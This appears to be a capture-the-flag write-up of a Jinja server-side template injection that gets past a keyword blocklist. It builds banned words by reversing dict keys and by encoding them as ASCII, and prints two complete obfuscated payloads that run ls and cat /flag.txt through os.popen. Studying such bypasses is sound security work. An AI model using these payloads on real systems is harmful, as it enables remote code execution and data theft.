# HackerWiki WriteUps

The application is vulnerable to Server Side Template Injection in the search functionality. This vulnerability occurs because the user's query input is directly injected into the template string without proper sanitization before rendering. For example, a basic SSTI confirmation payload like `{{7*7}}` works perfectly fine, returning 49

Although the application uses a blocklisting method to prevent SSTI, it fails to sanitize the input comprehensively. 

The application blocks functions like globals,builtins,import,os,popen,read,attr,pop,cycler,etc. To gain Remote Code Execution (RCE) and read the flag, we must construct a payload that dynamically bypassed all of these filters to execute shell commands. Here the SSTI is prevent only by the blocklisted words not the `function`.

- Since `'`,`"`,and `\` are restricted, we cannot create strings normally. The payload creatively uses the dict() function combined with Jinja filters (first,reverse,lower) to construct banned words from non blacklisted strings: 

```
# for import
{%set im=dict(tropmi=i)|first|reverse%}

# for os
{%set bm=dict(so=i)|first|reverse%}

# for read
{%set re=dict(daer=i)|first|reverse%}
```

- Because `pop` and `popen` are also blacklisted, payload can be crafted by a raw string format (%c) to convert ASCII codes into characters:

```
# for popen
{%set po=(wo*5)%(112,111,112,101,110)%}

# for cat /flag.txt
{%set ca=(wo*13)%(99,97,116,32,47,102,108,97,103,46,116,120,116)%}
```

## Putting all these heavily obfuscated pieces together

### The example payload for ls command

```
{%set at=dict(rtta=i)|first|reverse%}{%set wj=({}|select()|trim|list|batch(25)|first|last)%}{%set gl=dict(slabolg=i)|first|reverse%}{%set bu=dict(snitliub=i)|first|reverse%}{%set im=dict(tropmi=i)|first|reverse%}{%set bm=dict(so=i)|first|reverse%}{%set ls=dict(LS=i)|first|lower%}{%set re=dict(daer=i)|first|reverse%}{%set tt=({}|e|urlencode|first)%}{%set zx=tt+dict(c=i)|join%}{%set pp=(zx*3)%(112,111,112)%}{%set po=(zx*5)%(112,111,112,101,110)%}{{((((((((g,)|map(at,pp)|first,)|map(at,wj+wj+gl+wj+wj)|first).get(wj+wj+bu+wj+wj)).get(wj+wj+im+wj+wj)(bm),)|map(at,po)|first)(ls),)|map(at,re)|first)()}}
```

### The example command for cat /flag.txt 

```
{%set at=dict(rtta=i)|first|reverse%}{%set ii=e|slice(23)|string|batch(23)|first|last%}{%set gl=dict(slabolg=i)|first|reverse%}{%set bu=dict(snitliub=i)|first|reverse%}{%set im=dict(tropmi=i)|first|reverse%}{%set hx=dict(so=i)|first|reverse%}{%set re=dict(daer=i)|first|reverse%}{%set dn=({}|e|urlencode|first)%}{%set wo=dn+dict(c=i)|join%}{%set pp=(wo*3)%(112,111,112)%}{%set po=(wo*5)%(112,111,112,101,110)%}{%set ca=(wo*13)%(99,97,116,32,47,102,108,97,103,46,116,120,116)%}{{((((((((g,)|map(at,pp)|first,)|map(at,ii+ii+gl+ii+ii)|first).get(ii+ii+bu+ii+ii)).get(ii+ii+im+ii+ii)(hx),)|map(at,po)|first)(ca),)|map(at,re)|first)()}}
```

As this filter only blocks the words using blocklisting so we can bypass the filter by reverse the word in rendering time and use ascii conversions
